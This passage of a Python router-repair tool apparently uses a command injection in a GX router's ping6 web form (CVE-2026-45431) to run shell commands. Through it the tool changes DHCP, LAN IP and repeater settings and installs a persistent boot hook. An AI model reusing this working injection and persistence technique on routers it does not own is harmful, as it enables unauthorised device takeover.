                time.sleep(0.6 if changed else 1.5)
            except RuntimeError as exc:
                if "Could not read captcha" in str(exc) and attempt < attempts - 1:
                    # A different device (main router) may be answering at this
                    # address from the current source interface; pick the
                    # local interface that reaches the GX login page.
                    new_ip = find_gx_source_for(self.host, self.src_ip, timeout=1.5)
                    if new_ip and new_ip != self.src_ip:
                        old = self.src_ip
                        self.src_ip = new_ip
                        self.log(f"  Source IP changed: {old} -> {new_ip}")
                        self._notify_source_ip()
                        continue
                raise
        raise RuntimeError(
            f"Login network error from source IP {self.src_ip}: {last_exc!r}"
        )

    def login_after_restart(self, timeout=330):
        """Log in after the radio restart.

        If the PC's source IP changed, the router may still hold the admin
        session opened from the old IP (single-session firmware); it rejects a
        login from the new IP until that idle session expires (~300 s).  Poll
        until it expires, or raise the original error after timeout.
        """
        deadline = time.time() + timeout
        announced = False
        while True:
            try:
                self.login()
                return
            except RuntimeError as exc:
                if (
                    "Another admin session is already logged in" not in str(exc)
                    or time.time() >= deadline
                ):
                    raise
                if not announced:
                    self.log(
                        "  Router still holds the old admin session for the previous "
                        "source IP; waiting for it to expire (up to ~5 min) ..."
                    )
                    announced = True
                time.sleep(10)

    def logout(self, timeout=8):
        """Log out the current admin session (POST formLogout + checksum).

        The firmware allows only one admin session bound to the source
        address.  Logging out explicitly (e.g. before switching the admin
        connection from IPv6 to IPv4 after a LAN IP change) avoids the next
        login being rejected with "another user have logined" for ~5 minutes.
        """
        serial = "save=Logout&submit-url=%2Fadmin%2Flogout.asp&"
        flag = self._post_security_flag(serial)
        try:
            st, hd, data = self._raw_post(
                "/boaform/admin/formLogout",
                serial + "postSecurityFlag=" + flag,
                referer="/admin/logout.asp",
                timeout=timeout,
                retries=0,
            )
            self.log(f"  Logged out admin session (HTTP {st})")
            return True
        except Exception as exc:
            self.log(f"  Logout request failed ({exc!r})")
            return False

    def _wait_for_router(self, timeout=75):
        """Wait until the GX router web UI answers again after a restart.

        After a radio restart, LAN IP change or factory reset the PC's Wi-Fi
        can drop and come back with a new DHCP address, or IPv4 can resolve to
        the main router instead of the GX (LAN IP conflict).  When IPv4 stops
        answering, fall back to the GX's unique IPv6 link-local admin address
        (fe80::1%<interface index>) so the admin UI stays reachable.
        """
        deadline = time.time() + timeout
        last_err = None
        tried_ipv6 = False
        v6_host = None
        while time.time() < deadline:
            try:
                st, hd, body = self._raw_get("/admin/login.asp", timeout=4, retries=0)
                if st == 200 and is_gx_login_page(body):
                    return True
                last_err = f"HTTP {st}, {len(body)} bytes (not the GX login page)"
            except Exception as exc:
                last_err = repr(exc)
            # A radio restart or factory reset can drop the PC's Wi-Fi and give
            # it a new DHCP address once it reconnects.  When the old source IP
            # is gone (or the host is the shared factory-default 192.168.1.1,
            # where the OS route may prefer the main-router Ethernet interface),
            # find a local interface that actually reaches the GX login page.
            if (not local_ip_exists(self.src_ip)) or self.host == DEFAULT_ROUTER_IP:
                new_ip = find_gx_source_for(self.host, self.src_ip, timeout=1.5)
                if new_ip and new_ip != self.src_ip:
                    old = self.src_ip
                    self.src_ip = new_ip
                    self.log(f"  Network changed: source IP {old} -> {new_ip}")
                    self._notify_source_ip()
                    continue
            # IPv4 is not answering (either the source address is stale or the
            # router's IPv4 is taken by the main router).  Try the GX admin UI
            # over its unique IPv6 link-local address before giving up.
            if not tried_ipv6:
                v6_host = find_gx_ipv6_admin()
                if v6_host:
                    self.log(f"  IPv4 not answering; switching to IPv6 link-local {v6_host}")
                    self.host = v6_host
                    tried_ipv6 = True
                    self._notify_source_ip()
                    continue
            time.sleep(2)
        raise RuntimeError(
            f"Router web interface did not come back within {timeout}s ({last_err})"
        )

    # ---------------------------------------------------------------- site survey
    def site_survey(self):
        """Use the router's own WLAN site survey page to list nearby networks."""
        self.log("Fetching router site survey (GET /admin/wlsurvey.asp) ...")
        # Try to trigger a fresh scan via the page's refresh endpoint, then read results.
        try:
            body = urllib.parse.urlencode({
                "refresh": "1", "wlan_idx": "1",
                "submit-url": "/admin/wlsurvey.asp",
            })
            self._raw_post(
                "/boaform/admin/formWlSiteSurvey", body, referer="/admin/wlsurvey.asp"
            )
            self.log("  Scan refresh requested.")
        except Exception as e:
            self.log(f"  (refresh request skipped: {e})")

        st, hd, body = self._raw_get("/admin/wlsurvey.asp")
        txt = body.decode("utf-8", "replace")
        if len(txt) < 500 or "SSID" not in txt:
            raise RuntimeError(f"Site survey page not reachable (HTTP {st}, len {len(txt)})")

        nets = []
        # Each row: <tr> ... <td>SSID</td><td>BSSID</td><td>Channel</td>...<td>Encryption</td>
        rows = re.findall(r"<tr>(.*?)</tr>", txt, re.S)
        for row in rows:
            tds = re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)
            if len(tds) < 5:
                continue
            clean = [re.sub(r"<.*?>", "", t).strip() for t in tds]
            ssid = clean[0]
            bssid = clean[1] if len(clean) > 1 else ""
            channel = clean[2] if len(clean) > 2 else ""
            encrypt = clean[4] if len(clean) > 4 else ""
            if not ssid or ssid.lower() in ("ssid", ""):
                continue
            nets.append((ssid, bssid, channel, encrypt))
            self.log(f"  Survey: {ssid}  ch={channel}  {encrypt}")
        # de-duplicate preserving order
        seen = set()
        uniq = []
        for n in nets:
            if n[0] not in seen:
                seen.add(n[0])
                uniq.append(n)
        return uniq

    # ---------------------------------------------------------------- inject
    def inject(self, cmd, label="", log_output=True, retries=2):
        """Run a shell command on the router via its web command interface.

        Note: the formPing6 handler appends its own output redirect to the end
        of the shell line it runs.  That redirect overrides any `>` redirect in
        our last command and only captures the last command's stdout.  For
        multi-command injections wrap them in parentheses, e.g.
        "(cmd1; cmd2)", and never rely on a bare `> file` at top level - write
        files inside a grouped subshell "(echo ... > file; ...)".

        Transient connect/read timeouts are retried (the embedded web server
        can briefly stall while the radio/driver is busy).  Pass retries=0 for
        commands that must not run twice (e.g. appending boot-hook chunks).
        """
        body = (
            "pingAddr=" + urllib.parse.quote(";" + cmd)
            + "&wanif=65535&submit-url=/admin/ping6.asp"
        )
        data = None
        attempt = 0
        extra_bind_retry = 0
        while True:
            try:
                st, hd, data = self._raw_post(
                    "/boaform/admin/formPing6", body, referer="/admin/ping6.asp"
                )
                break
            except http.client.BadStatusLine as exc:
                raise RuntimeError(
                    f"Router admin session is not active for source IP {self.src_ip} "
                    "(the login page was returned instead of the command interface). "
                    "Another admin session may be active; log out there or wait up "
                    f"to 5 minutes for it to expire. ({exc})"
                )
            except OSError as exc:
                changed = self._recover_source_ip(exc)
                err = getattr(exc, "winerror", None) or getattr(exc, "errno", None)
                # WinError 10049 / EADDRNOTAVAIL happens before the request is
                # sent, so even a non-idempotent command (retries=0) is safe to
                # try once more after the source IP was refreshed.
                bind_failure = err in (10049, 99)
                can_retry = attempt < retries or (
                    bind_failure and changed and extra_bind_retry == 0
                )
                if can_retry:
                    if attempt >= retries:
                        extra_bind_retry += 1
                    attempt += 1
                    self.log(
                        f"  [{label or 'inject'}] transient network error ({exc!r}); "
                        + ("source IP refreshed, " if changed else "")
                        + f"retrying ({attempt}/{retries}) ..."
                    )
                    time.sleep(0.5 if changed else 2)
                    continue
                raise
        txt = data.decode("utf-8", "replace")
        if "ping Result" not in txt:
            flat = re.sub(r"\s+", " ", txt)[:200]
            raise RuntimeError(
                "Command interface returned an unexpected page (session expired "
                f"or access blocked): {flat}"
            )
        m = re.search(r"<pre>(.*?)(?:<form>|</pre>)", txt, re.S)
        output = m.group(1).strip() if m else ""
        if log_output:
            self.log(f"  [{label}] {output[:220]}")
        return output

    # ---------------------------------------------------------------- read-only state check
    def check_state_readonly(self):
        """Read current repeater state (read-only) and return a dict of raw outputs.

        Never changes router settings.  Pass the result to summarize_state()
        to decide FIXED / NOT FIXED.
        """
        self.log("Reading current repeater state (read-only) ...")
        results = {}
        results["lan_ip"] = self.inject("mib get LAN_IP_ADDR", "router LAN IP (running MIB)")
        results["lan_subnet"] = self.inject("mib get LAN_SUBNET", "router LAN subnet (running MIB)")
        results["lan_gateway_mib"] = self.inject(
            "mib get LAN_DHCP_GATEWAY", "router LAN gateway (running MIB)"
        )
        lan_ip = extract_value(results["lan_ip"])
        lan_subnet = extract_value(results["lan_subnet"])
        upstream_gateway = main_router_ip_for(lan_ip, lan_subnet)
        results["upstream_gateway"] = upstream_gateway

        results["repeater_mib"] = self.inject("mib get REPEATER_ENABLED2", "repeater (running MIB)")
        results["repeater_flash"] = self.inject("flash get REPEATER_ENABLED2", "repeater (flash)")
        results["uplink_disabled"] = self.inject(
            "mib get WLAN1_MBSSIB_TBL.5.wlanDisabled", "uplink wlanDisabled idx5"
        )
        results["uplink_ssid"] = self.inject("mib get WLAN1_MBSSIB_TBL.5.ssid", "uplink SSID idx5")
        results["uplink_mode"] = self.inject("mib get WLAN1_MBSSIB_TBL.5.wlanMode", "uplink wlanMode idx5")
        results["local_ssid"] = self.inject("mib get WLAN1_MBSSIB_TBL.0.ssid", "local AP SSID idx0")
        results["a4_enable"] = self.inject("iwpriv wlan1-vxd get_mib a4_enable", "a4_enable")
        results["link"] = self.inject(
            "(ifconfig wlan1-vxd 2>&1; echo __STA__; "
            "head -4 /proc/wlan1-vxd/sta_info 2>&1; echo __BR__; brctl show 2>&1; "
            f"echo __PING__; ping -c 1 -W 2 {upstream_gateway} 2>&1; "
            "echo __A4__; iwpriv wlan1-vxd get_mib a4_enable 2>&1)",
            f"link (wlan1-vxd + sta_info + br0 + ping upstream {upstream_gateway})",
        )
        results["dhcp_mode"] = self.inject("mib get DHCP_MODE", "DHCP mode (running MIB)")
        results["dhcp_flash"] = self.inject("flash get DHCP_MODE", "DHCP mode (flash)")
        results["config_xml"] = self.inject(
            "cat /var/config/config.xml 2>/dev/null | grep DHCP_MODE",
            "config.xml DHCP_MODE",
        )
        results["udhcpd"] = self.inject("ps | grep udhcpd | grep -v grep", "check udhcpd process")
        results["hook_file"] = self.inject(
            f"(ls -l {BOOT_HOOK_PATH} 2>&1; cat {BOOT_HOOK_PATH} 2>&1)",
            "boot hook file",
        )
        results["hook_proc"] = self.inject(
            "ps | grep run_customized_sdk | grep -v grep", "boot hook process"
        )
        results["default_route"] = self.inject(
            "route -n 2>&1 | awk '$1==\"0.0.0.0\" {print $2}'", "read default gateway", log_output=False
        )
        results["internet"] = self.check_internet()
        return results

    def check_internet(self, timeout=15):
        """Check internet connectivity through the router's repeater uplink.

        Pings a public DNS (8.8.8.8) via the router.  Returns a dict with
        'ok' (bool) and 'raw' (the inject output).  This is informational -
        it depends on the upstream router having internet, not just the patch.
        """
        self.log("Checking internet through the router (ping 8.8.8.8) ...")
        cmd = "(ping -c 3 -W 3 8.8.8.8 2>&1; echo __PING_DONE__)"
        try:
            out = self.inject(cmd, "internet ping 8.8.8.8", log_output=False)
        except Exception as exc:
            self.log(f"  Internet check failed to run: {exc!r}")
            return {"ok": False, "raw": str(exc)}
        ok = ("3 packets transmitted" in out and "0% packet loss" in out) or (
            "received, 0% packet loss" in out
        )
        if ok:
            self.log("  Internet OK - 8.8.8.8 reachable through the repeater uplink")
        else:
            self.log("  Internet NOT reachable (8.8.8.8 ping failed)")
        return {"ok": ok, "raw": out}

    # ---------------------------------------------------------------- injection gate
    def verify_injection(self):
        """Confirm the /boaform/admin/formPing6 command injection executes.

        Sends a harmless `echo` and checks that our token comes back in the
        response. On CVE-2026-45431-patched firmware the command is not run,
        so the patch must not proceed.
        """
        # The token only appears after shell expansion, so a router that just
        # echoes the submitted address back cannot false-pass this check.
        token = "GXTOOL_INJECTION_OK_7f3a"
        out = self.inject(
            "echo GXTOOL_INJECTION_$(echo OK)_7f3a", "injection check"
        )
        ok = token in out
        if ok:
            self.log("  Injection check OK - firmware is patchable.")
        else:
            self.log("  Injection check FAILED - command did not execute (patched firmware).")
        return ok

    # ---------------------------------------------------------------- patch steps
    def apply_a4_fix(self, force_reassoc=True):
        """Set a4_enable=0 on the client/uplink interface and verify the bytes."""
        self.log("Applying repeater fix: disable 4-address WDS (a4_enable=0) ...")
        self.inject("iwpriv wlan1-vxd set_mib a4_enable=0", "a4_enable=0")
        out = self.inject("iwpriv wlan1-vxd get_mib a4_enable", "verify a4_enable")
        b = parse_a4_bytes(out)
        if len(b) < 4 or any(x != "00" for x in b[:4]):
            raise RuntimeError(
                "a4_enable=0 did not verify (expected 00 00 00 00, got output %r). Aborting."
                % (out[:120],)
            )
        self.log("  a4_enable verified OFF (00 00 00 00)")
        if force_reassoc:
            # A station that associated while a4_enable was still 1 stays in
            # sta_info but its data path is dead.  Force a fresh association
            # with a4_enable=0 so the uplink (re)joins in 3-address mode.
            self.inject("iwpriv wlan1-vxd vxd_disassoc", "force re-association (vxd_disassoc)")
            self.log("  Forced wlan1-vxd re-association so it rejoins in 3-address mode")

    def disable_dhcp_server(self):
        """Disable the router's built-in DHCP server persistently.

        Commands (in this order):
          flash set DHCP_MODE 0   # write DHCP_MODE=0 to flash directly
          mib set DHCP_MODE 0     # update the running configd MIB as well
          killall udhcpd          # stop the running DHCP daemon immediately

        `flash set` alone only changes the flash copy; the running MIB stays
        at 2, so the UI reads DHCP_MODE=2 and the later `mib commit cs` would
        overwrite flash back to 2. Setting the running MIB keeps both copies
        at 0, so the final commit persists 0.

        Verifies:
          mib get DHCP_MODE   -> expects 0
          flash get DHCP_MODE -> expects 0
          ps | grep udhcpd    -> expects no udhcpd process
          /var/config/config.xml -> expects <Value Name="DHCP_MODE" Value="0"/>
            (written by mib commit; checked again in the final state check)
        """
        self.log("Disabling router DHCP server (persistent) ...")
        self.inject("flash set DHCP_MODE 0", "flash set DHCP_MODE 0")
        self.inject("mib set DHCP_MODE 0", "mib set DHCP_MODE 0")
        self.inject(
            "(killall udhcpd 2>/dev/null; usleep 300000; echo udhcpd_kill_sent)",
            "kill udhcpd",
        )

        out = self.inject("mib get DHCP_MODE", "verify DHCP_MODE (running MIB)")
        flash_out = self.inject("flash get DHCP_MODE", "verify DHCP_MODE (flash)")
        udhcpd_out = self.inject("ps | grep udhcpd | grep -v grep", "verify no udhcpd")
        xml_out = self.inject(
            "cat /var/config/config.xml 2>/dev/null | grep DHCP_MODE",
            "config.xml DHCP_MODE",
        )
        mib_ok = extract_value(out) == "0"
        flash_ok = extract_value(flash_out) == "0"
        udhcpd_ok = "udhcpd" not in udhcpd_out.lower()
        xml_vals = re.findall(
            r'Name\s*=\s*["\']DHCP_MODE["\'][^>]*Value\s*=\s*["\']([^"\']*)["\']',
            xml_out,
        )
        xml_ok = bool(xml_vals) and set(xml_vals) == {"0"}
        if not xml_ok:
            self.log(
                f"  NOTE: config.xml currently shows {xml_out[:100]!r}; "
                "the final mib commit writes DHCP_MODE=0 there."
            )
        if mib_ok and flash_ok and udhcpd_ok:
            self.log(
                "  DHCP server disabled (MIB=0, flash=0, no udhcpd, "
                f"config.xml={'DHCP_MODE=0' if xml_ok else 'pending commit'})"
            )
        else:
            raise RuntimeError(
                "DHCP disable did not verify: running MIB=%r, flash=%r, udhcpd=%r, config.xml=%r"
                % (out[:100], flash_out[:100], udhcpd_out[:100], xml_out[:100])
            )

    def enable_dhcp_server(self):
        """Re-enable the router's DHCP server (restores normal gateway mode).

        Sets DHCP_MODE=2 in both flash and the running MIB, sets LAN_DHCP=1,
        then commits so it persists across reboot. Intended for testing /
        restoring the router.
        """
        self.log("Re-enabling router DHCP server (persistent) ...")
        self.inject("flash set DHCP_MODE 2", "flash set DHCP_MODE 2")
        self.inject("mib set DHCP_MODE 2", "mib set DHCP_MODE 2")
        self.inject("mib set LAN_DHCP 1", "set LAN_DHCP=1")
        out = self.inject("mib get DHCP_MODE", "verify DHCP_MODE (running MIB)")
        flash_out = self.inject("flash get DHCP_MODE", "verify DHCP_MODE (flash)")
        mib_ok = ("DHCP_MODE=2" in out) or out.strip().endswith("=2") or out.strip() == "2"
        flash_ok = ("DHCP_MODE=2" in flash_out) or flash_out.strip().endswith("=2") or flash_out.strip() == "2"
        if mib_ok and flash_ok:
            self.inject("mib commit cs", "commit DHCP_MODE=2")
            self.log("  DHCP server re-enabled and committed (DHCP_MODE=2)")
        else:
            raise RuntimeError(
                "DHCP re-enable did not verify: running MIB=%r, flash=%r"
                % (out[:100], flash_out[:100])
            )

    # ---------------------------------------------------------- LAN IP conflict
    def _read_lan_config(self):
        """Read the running LAN IP and subnet mask from MIB (br0 fallback)."""
        ip = extract_value(self.inject(
            "mib get LAN_IP_ADDR", "read router LAN IP (MIB)", log_output=False
        ))
        mask = extract_value(self.inject(
            "mib get LAN_SUBNET", "read router LAN subnet (MIB)", log_output=False
        ))
        if not re.fullmatch(r"\d+\.\d+\.\d+\.\d+", ip or ""):
            out = self.inject("ifconfig br0 2>&1", "read br0 address", log_output=False)
            m = re.search(r"inet addr:(\d+\.\d+\.\d+\.\d+)", out)
            ip = ip or (m.group(1) if m else "")
            mm = re.search(r"Mask:(\d+\.\d+\.\d+\.\d+)", out)
            mask = mask or (mm.group(1) if mm else "")
        if not re.fullmatch(r"\d+\.\d+\.\d+\.\d+", mask or ""):
            mask = "255.255.255.0"
        return ip.strip(), mask.strip()

    def _wait_wlan1_active(self, timeout=25):
        """Wait briefly for the uplink station to associate (no ping)."""
        deadline = time.time() + timeout
        cmd = (
            "(if grep -q 'active: 1' /proc/wlan1-vxd/sta_info 2>/dev/null; "
            "then echo ASSOC_YES; else echo ASSOC_NO; fi)"
        )
        while time.time() < deadline:
            try:
                out = self.inject(cmd, "check uplink association", log_output=False)
            except Exception:
                out = ""
            if "ASSOC_YES" in out:
                return True
            time.sleep(2)
        return False

    def _lan_ip_in_use(self, ip):
        """Return True if ip already belongs to another host on the LAN/upstream.

        A ping plus a complete ARP entry (flags 0x2) catches both ICMP replies
        and hosts that answer ARP but drop pings.  An incomplete ARP entry
        (0x0) after a failed ping is ignored.
        """
        cmd = (
            f"(ping -c 1 -W 1 {ip} >/dev/null 2>&1; "
            f"awk '$1==\"{ip}\" && $3==\"0x2\" {{print \"INUSE\"}}' /proc/net/arp 2>/dev/null; "
            "echo __PROBE_DONE__)"
        )
        try:
            out = self.inject(cmd, f"probe LAN IP {ip}", log_output=False)
        except Exception as exc:
            self.log(f"    probe of {ip} failed ({exc!r}); assuming free")
            return False
        return "INUSE" in out

    def _verify_lan_ip(self, expected_ip):
        """Verify the LAN IP change persisted in MIB, flash, config.xml and br0."""
        mib_ip = extract_value(self.inject(
            "mib get LAN_IP_ADDR", "verify LAN IP (running MIB)", log_output=False
        ))
        flash_ip = extract_value(self.inject(
            "flash get LAN_IP_ADDR", "verify LAN IP (flash)", log_output=False
        ))
        gw_ip = extract_value(self.inject(
            "mib get LAN_DHCP_GATEWAY", "verify LAN gateway MIB", log_output=False
        ))
        xml = self.inject(
            "cat /var/config/config.xml 2>/dev/null | grep LAN_IP_ADDR",
            "verify config.xml LAN IP",
            log_output=False,
        )
        xml_vals = re.findall(
            r'Name\s*=\s*["\']LAN_IP_ADDR["\'][^>]*Value\s*=\s*["\']([^"\']*)["\']',
            xml,
        )
        br0 = self.inject("ifconfig br0 2>&1", "verify br0 address", log_output=False)
        problems = []
        if mib_ip != expected_ip:
            problems.append(f"MIB LAN_IP_ADDR={mib_ip!r}")
        if flash_ip != expected_ip:
            problems.append(f"flash LAN_IP_ADDR={flash_ip!r}")
        if not xml_vals or set(xml_vals) != {expected_ip}:
            problems.append(f"config.xml LAN_IP_ADDR={xml_vals!r}")
        if not re.search(r"inet addr:" + re.escape(expected_ip) + r"\b", br0):
            problems.append("br0 does not have the new address")
        if gw_ip and gw_ip != expected_ip:
            problems.append(f"LAN_DHCP_GATEWAY={gw_ip!r}")
        if problems:
            raise RuntimeError(
                f"LAN IP change to {expected_ip} did not verify: " + "; ".join(problems)
            )
        self.log(
            f"  LAN IP verified: {expected_ip} (MIB, flash, config.xml, br0, gateway MIB)"
        )

    def change_lan_ip(self, new_ip):
        """Change the router LAN IP through the stock LAN Interface form.

        POST /boaform/admin/formTcpipLanSetup with the exact DOM-ordered field
        list from /admin/tcpiplan.asp (only ip replaced) and postSecurityFlag.
        The handler applies the new br0 address immediately and persists it to
        MIB/flash/config.xml, but often leaves the HTTP request hanging, so a
        timeout here is expected.  Afterwards the engine switches self.host to
        the new IP, waits for the web UI, logs in, and verifies persistence.
        """
        old_host = self.host
        self.log(f"Changing router LAN IP from {old_host} to {new_ip} (stock LAN Interface form) ...")
        st, hd, body = self._raw_get("/admin/tcpiplan.asp")
        if st != 200:
            raise RuntimeError(f"Could not open LAN Interface page (HTTP {st})")
        page = body.decode("utf-8", "replace")
        fields = parse_tcpiplan_form(page)
        if not any(name == "ip" for name, _ in fields):
            raise RuntimeError("Could not parse the LAN Interface form (no ip field found)")
        post_body = build_lan_setup_post_body(fields, new_ip)
        self.log(
            f"  POST /boaform/admin/formTcpipLanSetup (ip={new_ip}, {len(post_body)} bytes)"
        )
        try:
            st, hd, data = self._raw_post(
                "/boaform/admin/formTcpipLanSetup",
                post_body,
                referer="/admin/tcpiplan.asp",
                timeout=10,
            )
            self.log(f"  Form response: HTTP {st} ({len(data)} bytes)")
        except Exception as exc:
            # Expected: br0 changes address while the handler is still running,
            # so the reply times out or the connection is dropped.
            self.log(f"  Connection dropped/timed out while applying LAN IP: {exc!r}")

        if self._is_ipv6_host():
            # The admin session is bound to the client source address.  Log
            # out over IPv6 before continuing on the new IPv4 address;
            # otherwise the single-session firmware rejects the IPv4 login as
            # "another user have logined" until the IPv6 session expires.
            self.logout()

        self.host = new_ip
        try:
            self._wait_for_router(timeout=60)
        except Exception as exc:
            # The change may have been rejected.  Prefer the old address if it
            # still answers; otherwise report that neither address answered.
            self.host = old_host
            try:
                self._wait_for_router(timeout=20)
            except Exception:
                self.host = new_ip
                raise RuntimeError(
                    f"Router did not answer at old LAN IP {old_host} or new LAN IP "
                    f"{new_ip} after LAN IP change ({exc})"
                )
            raise RuntimeError(
                f"LAN IP change to {new_ip} did not take effect; router still answers "
                f"at {old_host} ({exc})"
            )

        self.login_after_restart(timeout=180)
        self._verify_lan_ip(new_ip)
        return new_ip

    def resolve_lan_ip_conflict(self, probe_via_uplink=True):
        """Auto-change the router LAN IP if it conflicts with the main router.

        Detection: the router LAN IP is the first usable host of its subnet
        (e.g. 192.168.1.1), which is also the address main routers use, so
        bridged repeater traffic would have two devices claiming it.  A free
        high host in the same subnet is chosen (192.168.1.250 first, probing
        with ping + ARP), applied through the stock LAN Interface form, and
        verified.  Returns the new IP, or None when no conflict was detected.

        probe_via_uplink: True when the uplink bridge is already up, so the
        router's own ping/ARP probe reaches the upstream network.  False for
        the early call made BEFORE the repeater is enabled: there is no
        uplink yet, so waiting for wlan1-vxd to associate would only stall;
        candidates are probed locally on br0 instead.
        """
        self.log("Checking router LAN IP for conflict with the main router ...")
        lan_ip, lan_mask = self._read_lan_config()
        if not lan_ip_conflicts_with_main(lan_ip, lan_mask):
            self.log(
                f"  Router LAN IP {lan_ip or '--'} (mask {lan_mask}) is not the subnet "
                "gateway IP - no conflict change needed"
            )
            return None
        self.log(
            f"  CONFLICT: router LAN IP {lan_ip} is the subnet gateway IP, which the main "
            "router normally uses as well. Changing the router LAN IP automatically."
        )
        if not probe_via_uplink:
            self.log(
                "  Probing candidate LAN IPs locally (before the repeater bridge "
                "is enabled) ..."
            )
        elif self._wait_wlan1_active(timeout=25):
            self.log("  Uplink associated - probing candidate LAN IPs on the upstream network ...")
        else:
            self.log("  Uplink not associated yet - probing candidate LAN IPs locally ...")
        target = None
        for cand in candidate_lan_ips(lan_ip, lan_mask):
            if self._lan_ip_in_use(cand):
                self.log(f"    {cand} is already in use - trying next")
                continue
            target = cand
            break
        if not target:
            raise RuntimeError(
                f"Could not find a free LAN IP in {lan_ip}/{lan_mask} to resolve the "
                "conflict with the main router"
            )
        self.log(f"  Selected free LAN IP: {target}")
        self.change_lan_ip(target)
        return target

    def configure_uplink(self, ssid, psk):
        """Configure MBSSIB index 5 as the WPA2-PSK/AES client uplink."""
        self.log("Configuring client uplink (MBSSIB idx 5) to repeat upstream ...")
        base = "WLAN1_MBSSIB_TBL.5"
        settings = [
            ("multiap_bss_type", "0", "set uplink multiap_bss_type=0"),
            ("wlanDisabled", "0", "set uplink wlanDisabled=0"),
            ("wlanMode", "1", "set uplink wlanMode=1 (client)"),
            ("encrypt", "4", "set uplink encrypt=WPA2"),
            ("authType", "2", "set uplink authType=2"),
            ("wpaAuth", "2", "set uplink wpaAuth=WPA2-PSK"),
            ("wpa2UnicastCipher", "2", "set uplink wpa2 unicast cipher AES"),
            ("wpaPSKFormat", "0", "set uplink wpaPSKFormat=0"),
        ]
        for name, value, label in settings:
            self.inject(f"mib set {base}.{name} {value}", label)

        # SSID and PSK are quoted for the router's /bin/sh.  Never log the PSK.
        self.inject(f"mib set {base}.ssid {shell_quote(ssid)}", "set uplink SSID")
        self.inject(
            f"mib set {base}.wpaPSK {shell_quote(psk)}",
            "set uplink PSK (hidden)",
            log_output=False,
        )
        self.log("  Uplink PSK set (hidden)")

        # Verify every value from the running MIB.  The PSK is compared in
        # memory and never printed.
        checks = [(name, value) for name, value, _ in settings]
        checks.append(("ssid", ssid))
        checks.append(("wpaPSK", psk))
        for name, want in checks:
            raw = self.inject(f"mib get {base}.{name}", f"verify {name}", log_output=False)
            got = extract_value(raw)
            if got != str(want):
                shown = "<hidden>" if name == "wpaPSK" else repr(got)
                raise RuntimeError(
                    f"Uplink setting {base}.{name} did not verify "
                    f"(got {shown}, expected {'<hidden>' if name == 'wpaPSK' else repr(str(want))})"
                )
        self.log("  Uplink configured and verified (idx5: wlanDisabled=0, wlanMode=1, WPA2/AES, SSID+PSK)")

    def _ping6_body_len(self, cmd):
        """Length of the formPing6 POST body for an injected command.

        Boa silently returns an empty 200 response when the encoded body is
        too large (observed: ~509 bytes works, ~559 fails), so long writes are
        split into several small injections.
        """
        return len(
            "pingAddr=" + urllib.parse.quote(";" + cmd)
            + "&wanif=65535&submit-url=/admin/ping6.asp"
        )

    def persist_across_reboot(self):
        """Write the persistent boot hook to /var/config/run_customized_sdk.sh.

        /etc/runsdk.sh runs this file early in boot (PON_MODE=1).  The file is
        written through grouped subshells because the formPing6 handler appends
        its own output redirect to the shell line (a bare top-level `>` would
        be overridden).  The content is written to a temporary file in small
        chunks (Boa's POST body limit), read back and verified, then moved into
        place atomically so a partial hook can never replace a working one.
        """
        self.log(f"Installing boot hook in {BOOT_HOOK_PATH} ...")
        q = shell_quote
        tmp_path = BOOT_HOOK_PATH + ".new"
        max_body = 430

        chunks = []
        body = ""
        first = True
        for ln in BOOT_HOOK_LINES:
            op = ">" if first else ">>"
            piece = f"echo {q(ln)} {op} {tmp_path}"
            candidate = f"{body}; {piece}" if body else piece
            if body and self._ping6_body_len("(" + candidate + ")") > max_body:
                chunks.append("(" + body + ")")
                body = piece
            else:
                body = candidate
            first = False
        if body:
            chunks.append("(" + body + ")")

        if self._ping6_body_len(chunks[-1][:-1] + f"; chmod 755 {tmp_path}; sync)") <= max_body:
            chunks[-1] = chunks[-1][:-1] + f"; chmod 755 {tmp_path}; sync)"
        else:
            chunks.append(f"(chmod 755 {tmp_path}; sync)")

        self.log(f"  Writing hook in {len(chunks)} small command(s) ...")
        for i, cmd in enumerate(chunks, 1):
            if self._ping6_body_len(cmd) > 500:
                raise RuntimeError(
                    f"Internal error: boot hook chunk {i} too large for formPing6 "
                    f"({self._ping6_body_len(cmd)} bytes)"
                )
            self.inject(cmd, f"write boot hook ({i}/{len(chunks)})", retries=0)

        raw = self.inject(f"cat {tmp_path}", "verify boot hook (new file)")
        got = [ln.strip() for ln in raw.splitlines()]
        missing = [ln for ln in BOOT_HOOK_LINES if ln not in got]
        if missing:
            self.inject(f"rm -f {tmp_path}", "remove bad boot hook", log_output=False)
            raise RuntimeError(
                "Boot hook verification failed - missing line(s) in "
                f"{tmp_path}: {missing!r}"
            )

        self.inject(
            f"(mv {tmp_path} {BOOT_HOOK_PATH}; sync; ls -l {BOOT_HOOK_PATH})",
            "activate boot hook",
            retries=0,
        )
        raw = self.inject(f"cat {BOOT_HOOK_PATH}", "verify boot hook (final)")
        got = [ln.strip() for ln in raw.splitlines()]
        missing = [ln for ln in BOOT_HOOK_LINES if ln not in got]
        if missing:
            raise RuntimeError(
                "Boot hook verification failed after move - missing line(s) in "
                f"{BOOT_HOOK_PATH}: {missing!r}"
            )
        self.log(f"  Boot hook written and verified ({len(BOOT_HOOK_LINES)} lines)")

    def start_hook_live(self):
        """Run the installed boot hook now so a4_enable=0 is held during apply."""
        self.log("Starting boot hook loop now ...")
        ps = self.inject(
            "ps | grep run_customized_sdk | grep -v grep",
            "hook process",
            log_output=False,
        )
        if "run_customized_sdk" in ps:
            self.log("  Boot hook loop process is already running")
            return
        out = self.inject(
            f"(sh {BOOT_HOOK_PATH}; echo hook_start_rc=$?)",
            "start boot hook",
            retries=0,
        )
        if "hook_start_rc=0" not in out:
            raise RuntimeError(f"Boot hook did not start cleanly: {out[:160]!r}")
        deadline = time.time() + 15
        while time.time() < deadline:
            ps = self.inject(
                "ps | grep run_customized_sdk | grep -v grep",
                "hook process",
                log_output=False,
            )
            if "run_customized_sdk" in ps:
                self.log("  Boot hook loop process is running")
                return
            time.sleep(1)
        raise RuntimeError("Boot hook loop process is not running after start")

    def enable_universal_repeater(self):
        """Submit the stock Basic Settings form (wlbasic.asp, wlan_idx=1).

        Posts the exact DOM-ordered field list with repeaterEnabled=ON and
        postSecurityFlag checksum.  The local SSID is read from MIB
        WLAN1_MBSSIB_TBL.0.ssid (authoritative for the 2.4 GHz radio).  The
        router restarts the radio and drops the connection; wait for the web
        UI, log in again and verify REPEATER_ENABLED2=1.
        """
        self.log("Submitting stock Basic Settings form (repeaterEnabled=ON, wlan_idx=1) ...")
        # The direct wlbasic.asp page can reflect whichever radio the web
        # session last viewed (often the 5 GHz radio), so the running MIB of
